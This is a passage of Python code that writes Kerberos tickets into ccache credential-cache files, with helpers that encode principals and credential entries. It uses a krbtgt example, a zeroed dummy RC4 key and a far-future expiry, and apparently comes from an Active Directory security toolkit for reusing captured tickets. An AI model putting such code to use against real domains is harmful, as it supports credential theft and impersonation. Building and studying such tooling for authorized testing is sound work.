            ccache_data += b'\x05\x04'

            # Header length (empty header for v4)
            ccache_data += b'\x00\x0c'
            # Header tag 1 (deltatime) with zero offset
            ccache_data += b'\x00\x01\x00\x08\x00\x00\x00\x00\x00\x00\x00\x00'

            # Default principal
            ccache_data += _encode_ccache_principal(client, realm)

            # Number of credentials: 1
            # Credential entry
            ccache_data += _encode_ccache_credential(
                client, realm, service, raw_ticket,
            )

            with open(path, "wb") as fh:
                fh.write(bytes(ccache_data))

            return True
        except Exception:
            return False

    # ======================================================================
    # Internal helpers -- utility
    # ======================================================================

    @staticmethod
    def _ensure_directory(path: str) -> None:
        """Create directory if it does not exist."""
        os.makedirs(path, exist_ok=True)

    @staticmethod
    def _truncate(text: str, max_len: int) -> str:
        """Truncate text with ellipsis."""
        if len(text) <= max_len:
            return text
        return text[: max_len - 3] + "..."


# ---------------------------------------------------------------------------
# ccache encoding helpers (module-level functions)
# ---------------------------------------------------------------------------

def _encode_ccache_principal(name: str, realm: str) -> bytes:
    """Encode a principal for the ccache file format.

    ccache principal format:
    - name_type (4 bytes, uint32): 1 = KRB5_NT_PRINCIPAL
    - num_components (4 bytes, uint32)
    - realm: counted_octet_string
    - components: array of counted_octet_string

    A counted_octet_string is:
    - length (4 bytes, uint32)
    - data (length bytes)
    """
    import struct

    data = bytearray()

    # Name type: KRB5_NT_PRINCIPAL = 1
    data += struct.pack('>I', 1)

    # Split name into components (e.g., "krbtgt/CORP.LOCAL" -> ["krbtgt", "CORP.LOCAL"])
    components = name.split("/") if "/" in name else [name]
    data += struct.pack('>I', len(components))

    # Realm
    realm_bytes = realm.encode('utf-8')
    data += struct.pack('>I', len(realm_bytes))
    data += realm_bytes

    # Components
    for comp in components:
        comp_bytes = comp.encode('utf-8')
        data += struct.pack('>I', len(comp_bytes))
        data += comp_bytes

    return bytes(data)


def _encode_ccache_credential(
    client: str,
    realm: str,
    service: str,
    ticket_data: bytes,
) -> bytes:
    """Encode a credential entry for the ccache file format.

    This produces a minimal credential entry with the ticket data.
    Times are set to zero (indicating unknown/maximum validity).
    """
    import struct

    data = bytearray()

    # Client principal
    data += _encode_ccache_principal(client, realm)

    # Server principal
    data += _encode_ccache_principal(service, realm)

    # Key: keytype (2 bytes) + etype (2 bytes) + keylen (2 bytes) + keydata
    # Use a dummy key since we have the full ticket
    data += struct.pack('>H', 23)   # keytype: RC4
    data += struct.pack('>H', 0)    # padding
    data += struct.pack('>H', 16)   # key length
    data += b'\x00' * 16            # dummy key

    # Timestamps: authtime, starttime, endtime, renew_till (each 4 bytes)
    data += struct.pack('>I', 0)    # authtime
    data += struct.pack('>I', 0)    # starttime
    data += struct.pack('>I', 0x7FFFFFFF)  # endtime (far future)
    data += struct.pack('>I', 0x7FFFFFFF)  # renew_till

    # is_skey (1 byte)
    data += struct.pack('>B', 0)

    # Ticket flags (4 bytes)
    data += struct.pack('>I', 0x50800000)  # forwardable, renewable, initial

    # Number of addresses (4 bytes)
    data += struct.pack('>I', 0)

    # Number of authdata (4 bytes)
    data += struct.pack('>I', 0)

    # Ticket (counted_octet_string)
    data += struct.pack('>I', len(ticket_data))
    data += ticket_data

    # Second ticket (empty)
    data += struct.pack('>I', 0)

    return bytes(data)
